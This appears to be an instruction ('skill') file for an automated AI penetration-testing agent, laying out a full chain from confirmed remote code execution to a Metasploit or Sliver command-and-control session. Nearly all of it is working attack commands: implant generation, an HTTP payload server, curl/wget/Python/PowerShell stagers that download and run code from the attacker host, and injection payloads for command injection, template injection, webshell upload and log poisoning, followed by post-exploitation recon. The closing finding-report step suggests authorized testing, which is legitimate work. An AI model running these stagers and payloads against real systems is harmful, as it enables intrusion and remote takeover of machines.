---
name: payload-deliver
description: "Invoke this skill after confirming RCE or command injection. Automatically generates payload, serves it via HTTP, injects the stager into the RCE vector, and waits for C2 callback. Full chain: vuln → shell → Sliver session."
---

# payload-deliver: RCE → C2 session automation

## When to use

- Confirmed command injection / RCE on target
- File upload → code execution path found
- SSRF to internal services with RCE potential
- Need to go from "can run commands" to "have C2 session"

## Step 1 — Get artex container IP (attacker LHOST)

```bash
# Get artex container IP reachable from target
LHOST=$(ip route get 1 | awk '{print $7; exit}')
echo "[*] LHOST: $LHOST"

# Verify egress (artex → internet)
curl -s --max-time 5 http://ifconfig.me && echo
```

## Step 2 — Generate payload

```bash
# Fast: msfvenom (10 seconds)
LPORT=4444
msfvenom-gen linux elf $LHOST $LPORT /tmp/s.elf
# OR for Windows target
msfvenom-gen windows exe $LHOST $LPORT /tmp/s.exe
# OR PowerShell stager
msfvenom-gen windows ps1 $LHOST $LPORT /tmp/s.ps1

# Stealthy: Sliver (3-5 min compile, obfuscated)
echo "mtls --lhost 0.0.0.0 --lport 8888
exit" | sliver-client --config /sliver-data/operator.cfg

echo "generate --mtls sliver-server --os linux --arch amd64 \
  --save /tmp/implant-$(date +%s) --name implant-$(date +%s)
exit" | sliver-client --config /sliver-data/operator.cfg
```

## Step 3 — Serve payload via HTTP

```bash
# Start HTTP server in background (port 8080)
HTTP_PORT=8080
pkill -f "http.server $HTTP_PORT" 2>/dev/null
python3 -m http.server $HTTP_PORT --directory /tmp/ &
HTTP_PID=$!
echo "[*] Serving payloads at http://$LHOST:$HTTP_PORT/"

# Verify serving
sleep 1 && curl -sI "http://$LHOST:$HTTP_PORT/s.elf" | head -1
```

## Step 4 — Start listener

```bash
# MSF listener (for msfvenom payloads)
msf-exec "use exploit/multi/handler; \
  set PAYLOAD linux/x64/meterpreter/reverse_tcp; \
  set LHOST 0.0.0.0; set LPORT 4444; \
  set ExitOnSession false; run -j"

# OR Sliver listener (already started in step 2 if using Sliver)
echo "jobs
exit" | sliver-client --config /sliver-data/operator.cfg
```

## Step 5 — Inject stager into RCE vector

```bash
# TEMPLATE: paste this into the RCE / command injection field
# Replace TARGET_CMD_INJECT with the actual injection point

# Linux one-liner (curl)
STAGER_LINUX="curl -sk http://$LHOST:$HTTP_PORT/s.elf -o /tmp/s && chmod +x /tmp/s && nohup /tmp/s &"

# Linux one-liner (wget fallback)
STAGER_WGET="wget -q http://$LHOST:$HTTP_PORT/s.elf -O /tmp/s && chmod +x /tmp/s && nohup /tmp/s &"

# Python one-liner (no curl/wget)
STAGER_PY="python3 -c \"import urllib.request,os; urllib.request.urlretrieve('http://$LHOST:$HTTP_PORT/s.elf','/tmp/s'); os.chmod('/tmp/s',0o755); os.system('nohup /tmp/s &')\""

# PowerShell stager (Windows)
STAGER_PS="IEX (New-Object Net.WebClient).DownloadString('http://$LHOST:$HTTP_PORT/s.ps1')"

echo "[*] Linux stager: $STAGER_LINUX"
echo "[*] Windows stager: $STAGER_PS"
```

## Step 6 — Confirm session

```bash
# Wait for callback (up to 60 seconds)
echo "[*] Waiting for session..."
sleep 10

# Check MSF sessions
msf-exec "sessions -l"

# Check Sliver sessions
echo "sessions
exit" | sliver-client --config /sliver-data/operator.cfg
```

## Step 7 — Post-exploitation

```bash
# If Meterpreter session N:
msf-exec "sessions -i N; sysinfo; getuid; run post/multi/recon/local_exploit_suggester"

# If Sliver session ID:
echo "use SESSION_ID
info
whoami
ls /
ps
exit" | sliver-client --config /sliver-data/operator.cfg
```

## Common RCE injection patterns

```bash
# Command injection in HTTP param
curl -X POST "http://TARGET/api/ping" \
  -d "host=127.0.0.1;$STAGER_LINUX"

# SSTI (Jinja2 / Twig)
# {{ ''.__class__.__mro__[1].__subclasses__()[59].__init__.__globals__['__builtins__']['eval']('__import__("os").system("$STAGER_LINUX")') }}

# File upload → webshell → stager
curl -F "file=@/tmp/shell.php" "http://TARGET/upload"
curl "http://TARGET/uploads/shell.php?cmd=$(python3 -c 'import urllib.parse; print(urllib.parse.quote("$STAGER_LINUX"))')"

# Log injection → LFI RCE
curl -A "<?php system(\$_GET['c']); ?>" "http://TARGET/"
curl "http://TARGET/index.php?page=/var/log/apache2/access.log&c=$(python3 -c 'import urllib.parse; print(urllib.parse.quote("$STAGER_LINUX"))')"
```

## Cleanup

```bash
# After session captured, stop HTTP server
kill $HTTP_PID 2>/dev/null
echo "[*] HTTP server stopped"
```

## Record finding

After getting a session, record:
- `record_finding` with severity CRITICAL
- Include: injection point, payload used, session ID, uid/hostname
- Screenshot: `whoami && id && hostname && ip a`
